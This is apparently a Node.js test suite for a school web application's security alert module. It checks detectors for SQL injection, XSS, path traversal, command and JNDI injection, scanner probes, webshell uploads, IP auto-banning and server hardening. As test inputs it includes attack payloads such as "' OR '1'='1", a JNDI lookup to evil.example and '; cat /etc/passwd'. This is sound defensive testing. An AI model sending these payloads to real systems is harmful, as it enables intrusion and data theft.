import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  createFileIntegrityMonitor,
  detectAdminRoleEscalation,
  detectCommandOrTemplateInjection,
  detectMassDeleteAnomaly,
  detectPathOrScannerProbe,
  detectScannerUserAgent,
  detectSqlInjection,
  detectXssPayload,
  evaluateUnauthorizedAccess,
  getBannedIps,
  inspectBodyThreats,
  isIpBanned,
  loadBannedIpsFromDb,
  migratePlaintextPasswordsToPbkdf2,
  recordAttackStrike,
  saveBannedIpsToDb,
  shouldAlertUniqueBug,
  unbanIp,
} from '../server/utils/securityAlertMonitor.mjs';

test('detectSqlInjection catches SQLi payloads and avoids false positives on normal school text', () => {
  const attacks = [
    "' OR '1'='1",
    "1 UNION SELECT username, password FROM users",
    "siswa'; DROP TABLE mst_students; --",
    "1 AND pg_sleep(5)",
    "x' OR 1=1--",
    "SELECT * FROM information_schema.tables",
  ];
  for (const payload of attacks) {
    const res = detectSqlInjection(payload);
    assert.ok(res, `Expected SQLi detection for: ${payload}`);
    assert.equal(res.category, 'sqlInjection');
  }

  const safeInputs = [
    "SMK Karya Guna 2 Bekasi",
    "Jum'at berkah atau hari libur nasional",
    "Ma'ruf Amin, S.Pd — Guru Matematika",
    "Siswa izin sakit demam dan istirahat di rumah",
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk",
  ];
  for (const text of safeInputs) {
    assert.equal(detectSqlInjection(text), null, `Unexpected false positive for: ${text}`);
  }
});

test('detectPathOrScannerProbe catches traversal, sensitive file probes, and query SQLi', () => {
  assert.equal(detectPathOrScannerProbe('/.env', '/.env')?.rule, 'ENV_OR_GIT_PROBE');
  assert.equal(detectPathOrScannerProbe('/wp-login.php', '/wp-login.php')?.rule, 'CMS_OR_ADMIN_SCANNER');
  assert.equal(detectPathOrScannerProbe('/api/file/../../etc/passwd', '/api/file/../../etc/passwd')?.rule, 'PATH_TRAVERSAL');
  assert.equal(detectPathOrScannerProbe('/%252e%252e/.env', '/%252e%252e/.env')?.rule, 'PATH_TRAVERSAL');
  assert.equal(detectPathOrScannerProbe('/uploads/shell.php', '/uploads/shell.php')?.rule, 'CMS_OR_ADMIN_SCANNER');
  assert.equal(detectPathOrScannerProbe('/uploads/custom-drop.php', '/uploads/custom-drop.php')?.rule, 'SERVER_SCRIPT_EXT');
  assert.equal(detectPathOrScannerProbe("/api/students?search=' OR '1'='1", '/api/students')?.category, 'sqlInjection');

  // Normal routes pass cleanly
  assert.equal(detectPathOrScannerProbe('/api/data/load?view=dashboard', '/api/data/load'), null);
  assert.equal(detectPathOrScannerProbe('/api/students?page=1&limit=100&kelas=XII+TKJ+1', '/api/students'), null);
});

test('inspectBodyThreats blocks dangerous uploads, webshells, and SVG XSS while allowing valid PNG/PDF', () => {
  assert.equal(inspectBodyThreats({ fileName: 'dropper.php', fileData: 'abc' })?.rule, 'DANGEROUS_FILE_EXTENSION');
  assert.equal(inspectBodyThreats({ filename: 'foto.jpg.php' })?.rule, 'DANGEROUS_FILE_EXTENSION');
  assert.equal(inspectBodyThreats({ fileName: '../server/evil.mjs' })?.rule, 'FILENAME_PATH_TRAVERSAL');

  const syntheticScript = ['<', '?php ', 'echo 1; ', '?', '>'].join('');
  const scriptB64 = Buffer.from(syntheticScript).toString('base64');
  assert.equal(
    inspectBodyThreats({ fileData: `data:image/jpeg;base64,${scriptB64}` })?.rule,
    'WEBSHELL_IN_UPLOAD'
  );

  const svgXssB64 = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').toString('base64');
  assert.equal(
    inspectBodyThreats({ photo: `data:image/svg+xml;base64,${svgXssB64}` })?.rule,
    'SVG_SCRIPT_INJECTION'
  );

  // Legitimate PNG upload and normal form submission pass
  const safePng = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
  assert.equal(inspectBodyThreats({ fileName: 'surat_sakit.png', fileData: safePng, note: 'Demam tinggi' }), null);
});

test('detectXssPayload and inspectBodyThreats catch XSS probes in login payloads and query strings without false positives', () => {
  assert.equal(detectXssPayload('<script>alert(1)</script>')?.rule, 'XSS_SCRIPT_TAG');
  assert.equal(detectXssPayload('<img src=x onerror=alert(1)>')?.rule, 'XSS_EVENT_HANDLER');
  assert.equal(detectXssPayload('javascript:alert(document.cookie)')?.rule, 'XSS_JS_PROTOCOL');
  assert.equal(inspectBodyThreats({ username: '<img src=x onerror=alert(1)>', password: '123' }, '/api/auth/login')?.category, 'xssInjection');
  assert.equal(inspectBodyThreats({ username: '<script>alert(1)</script>', password: '123' }, '/api/auth/login')?.rule, 'XSS_SCRIPT_TAG');
  assert.equal(detectPathOrScannerProbe('/api/auth/login?next=%3Cscript%3Ealert(1)%3C/script%3E', '/api/auth/login')?.category, 'xssInjection');

  // Benign school text must not trigger false positives
  assert.equal(detectXssPayload('Ahmad Fahrul Abidin, S.Kom'), null);
  assert.equal(detectXssPayload('Nilai > 80 dan < 100 untuk kelas XI TKJ 2'), null);
  assert.equal(inspectBodyThreats({ username: '252610001', note: 'Izin sakit demam' }, '/api/auth/login'), null);
});

test('detectCommandOrTemplateInjection and detectScannerUserAgent catch exploit probes without false positives', () => {
  assert.equal(detectCommandOrTemplateInjection('${jndi:ldap://evil.example/a}')?.rule, 'JNDI_INJECTION');
  assert.equal(detectCommandOrTemplateInjection('; cat /etc/passwd')?.rule, 'CMD_INJECTION');
  assert.equal(detectCommandOrTemplateInjection('{{7*7}}')?.rule, 'SSTI_PROBE');
  assert.equal(detectCommandOrTemplateInjection('Materi jaringan kelas XI TKJ 2'), null);

  assert.equal(detectScannerUserAgent('sqlmap/1.8.2#stable (https://sqlmap.org)')?.rule, 'SCANNER_USER_AGENT');
  assert.equal(detectScannerUserAgent('Nuclei - Open-source project')?.rule, 'SCANNER_USER_AGENT');
  assert.equal(detectScannerUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'), null);

  assert.equal(detectPathOrScannerProbe('/actuator/env', '/actuator/env')?.rule, 'CMS_OR_ADMIN_SCANNER');
  assert.equal(detectPathOrScannerProbe('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php')?.rule, 'CMS_OR_ADMIN_SCANNER');
});

test('evaluateUnauthorizedAccess immediately alerts on student privilege probe and IP 403 bursts', () => {
  const studentProbe = evaluateUnauthorizedAccess({
    ip: '10.0.0.5',
    pathname: '/api/data/load',
    method: 'GET',
    statusCode: 403,
    session: { role: 'siswa', username: '252610001' },
  });
  assert.equal(studentProbe?.rule, 'STUDENT_PRIVILEGE_PROBE');

  // IP 403 burst triggers on 5th forbidden hit
  let burstAlert = null;
  for (let i = 0; i < 5; i++) {
    burstAlert = evaluateUnauthorizedAccess({
      ip: '198.51.100.77',
      pathname: `/api/admin/probe-${i}`,
      method: 'GET',
      statusCode: 403,
      session: null,
    });
  }
  assert.equal(burstAlert?.rule, 'UNAUTHORIZED_BURST');
});

test('evaluateUnauthorizedAccess ignores logged-out session checks', () => {
  let alert = null;
  for (let i = 0; i < 15; i++) {
    alert = evaluateUnauthorizedAccess({ ip: '203.0.113.9', pathname: '/api/auth/session', method: 'GET', statusCode: 401, session: null }) || alert;
  }
  assert.equal(alert, null);
});

test('shouldAlertUniqueBug deduplicates repeated signatures and allows distinct new bugs', () => {
  const sigA = `test-bug-a-${Date.now()}`;
  const sigB = `test-bug-b-${Date.now()}`;
  assert.equal(shouldAlertUniqueBug(sigA), true);
  assert.equal(shouldAlertUniqueBug(sigA), false);
  assert.equal(shouldAlertUniqueBug(sigB), true);
});

test('FileIntegrityMonitor detects injected script file, modified file, and deleted file', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'kurmon-fim-test-'));
  try {
    const serverDir = path.join(tmpDir, 'server');
    fs.mkdirSync(serverDir, { recursive: true });
    fs.writeFileSync(path.join(serverDir, 'index.mjs'), 'export const ok = true;\n');

    const anomalies = [];
    const fim = createFileIntegrityMonitor({
      rootDir: tmpDir,
      dirs: ['server'],
      extraFiles: [],
      onAnomaly: (res) => anomalies.push(res),
    });

    const base = fim.initBaseline();
    assert.equal(base.totalFiles, 1);

    // Clean scan -> no anomaly
    const clean = fim.scan();
    assert.equal(clean.added.length, 0);
    assert.equal(anomalies.length, 0);

    // Inject unexpected script file + modify existing file
    fs.writeFileSync(path.join(serverDir, 'injected.mjs'), 'export const injected = "child_process";\n');
    fs.writeFileSync(path.join(serverDir, 'index.mjs'), 'export const ok = false;\n');

    const detected = fim.scan();
    assert.deepEqual(detected.added, ['server/injected.mjs']);
    assert.deepEqual(detected.modified, ['server/index.mjs']);
    assert.ok(detected.suspicious.some(s => s.file === 'server/injected.mjs' && s.reason === 'WEBSHELL_SIGNATURE'));
    assert.equal(anomalies.length, 1);

    // Delete file -> detected as deleted
    fs.unlinkSync(path.join(serverDir, 'injected.mjs'));
    const afterDelete = fim.scan();
    assert.deepEqual(afterDelete.deleted, ['server/injected.mjs']);
    assert.equal(anomalies.length, 2);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('auto-ban IP blocks attacker after 3 strikes and unbanIp restores access', () => {
  const ip = '203.0.113.42';
  unbanIp(ip);
  assert.equal(isIpBanned(ip), null);

  const s1 = recordAttackStrike({ ip, rule: 'UNION_SELECT', pathname: '/api/students' });
  assert.equal(s1.banned, false);
  const s2 = recordAttackStrike({ ip, rule: 'ENV_OR_GIT_PROBE', pathname: '/.env' });
  assert.equal(s2.banned, false);
  const s3 = recordAttackStrike({ ip, rule: 'DANGEROUS_FILE_EXTENSION', pathname: '/api/upload' });
  assert.equal(s3.banned, true);
  assert.equal(s3.newlyBanned, true);

  assert.ok(isIpBanned(ip));
  assert.ok(getBannedIps().some(b => b.ip === ip));

  assert.equal(unbanIp(ip), true);
  assert.equal(isIpBanned(ip), null);
});

test('mass delete anomaly and admin role escalation detectors catch risky changes', () => {
  assert.equal(detectMassDeleteAnomaly({ entity: 'siswa', beforeCount: 100, afterCount: 95 }), null);
  const drop = detectMassDeleteAnomaly({ entity: 'siswa', beforeCount: 100, afterCount: 70 });
  assert.equal(drop?.dropped, 30);
  assert.equal(drop?.percent, 30);

  const existing = new Map([
    ['g1', { code: 'G1', name: 'Guru 1', role: 'guru' }],
    ['adm1', { code: 'ADM1', name: 'Existing Admin', role: 'admin' }],
  ]);
  const escalated = detectAdminRoleEscalation({
    incomingList: [
      { code: 'G1', name: 'Guru 1', role: 'superadmin' },
      { code: 'ADM1', name: 'Existing Admin', role: 'admin' },
    ],
    existingMap: existing,
  });
  assert.equal(escalated.length, 1);
  assert.equal(escalated[0].id, 'g1');
});

test('migratePlaintextPasswordsToPbkdf2 hashes only plaintext rows without touching already hashed rows', async () => {
  const updated = [];
  const mockDb = {
    query: async (sql, params) => {
      if (sql.startsWith('SELECT id, payload FROM mst_teachers')) {
        return {
          rows: [
            { id: '19', payload: { code: '19', password: '123' } },
            { id: '20', payload: { code: '20', password: 'pbkdf2-sha256:100000:aa:bb' } },
            { id: '1', payload: { code: '1', password: '' } },
          ],
        };
      }
      if (sql.startsWith('SELECT id, payload FROM')) return { rows: [] };
      if (sql.startsWith('UPDATE mst_teachers')) {
        updated.push({ id: params[1], hash: params[0] });
      }
      return { rows: [] };
    },
  };
  const stats = await migratePlaintextPasswordsToPbkdf2(mockDb, async (plain) => `pbkdf2-sha256:100000:salt:${plain}`);
  assert.equal(stats.teachers, 1);
  assert.equal(stats.total, 1);
  assert.deepEqual(updated, [{ id: '19', hash: 'pbkdf2-sha256:100000:salt:123' }]);
});

test('nginx.conf blocks dotfiles, dangerous extensions, hides server tokens, restores Cloudflare real IP, and enables strict HSTS', () => {
  const nginx = fs.readFileSync('nginx.conf', 'utf8');
  assert.match(nginx, /server_tokens\s+off;/);
  assert.match(nginx, /max-age=31536000;\s*includeSubDomains/);
  assert.match(nginx, /location\s+~\s+\/\\\.\(\?!well-known\)/);
  assert.match(nginx, /php\\d\?\|phtml\|phar/);
  assert.match(nginx, /real_ip_header\s+CF-Connecting-IP;/);
});

test('recordAttackStrike never auto-bans private Docker/proxy gateway IPs', () => {
  const gatewayIp = '172.18.0.1';
  unbanIp(gatewayIp);
  for (let i = 0; i < 5; i++) {
    recordAttackStrike({ ip: gatewayIp, rule: 'XSS_SCRIPT_TAG', pathname: '/api/auth/login' });
  }
  assert.equal(isIpBanned(gatewayIp), null);
});

test('banned IPs persist cleanly to app_data and restore unexpired entries on startup', async () => {
  const ip = '198.51.100.205';
  unbanIp(ip);
  recordAttackStrike({ ip, rule: 'UNION_SELECT', pathname: '/api/students' });
  recordAttackStrike({ ip, rule: 'UNION_SELECT', pathname: '/api/students' });
  recordAttackStrike({ ip, rule: 'UNION_SELECT', pathname: '/api/students' });

  let savedJson = null;
  const mockDb = {
    query: async (sql, params) => {
      if (sql.includes('INSERT INTO app_data')) {
        savedJson = params[0];
        return { rows: [] };
      }
      if (sql.includes("store_key = 'security_banned_ips'")) {
        return { rows: savedJson ? [{ data: savedJson }] : [] };
      }
      return { rows: [] };
    },
  };

  await saveBannedIpsToDb(mockDb);
  assert.ok(savedJson && savedJson.includes(ip));

  unbanIp(ip);
  assert.equal(isIpBanned(ip), null);

  const loaded = await loadBannedIpsFromDb(mockDb);
  assert.ok(loaded >= 1);
  assert.ok(isIpBanned(ip));
  unbanIp(ip);
});

test('Docker backend enforces non-root user, read-only server mount, and healthchecks', () => {
  const dockerfile = fs.readFileSync('Dockerfile.backend', 'utf8');
  assert.match(dockerfile, /USER\s+node/);
  assert.match(dockerfile, /HEALTHCHECK/);

  const compose = fs.readFileSync('docker-compose.yml', 'utf8');
  assert.match(compose, /\.\/server:\/app\/server:ro/);
  assert.match(compose, /healthcheck:/);
});
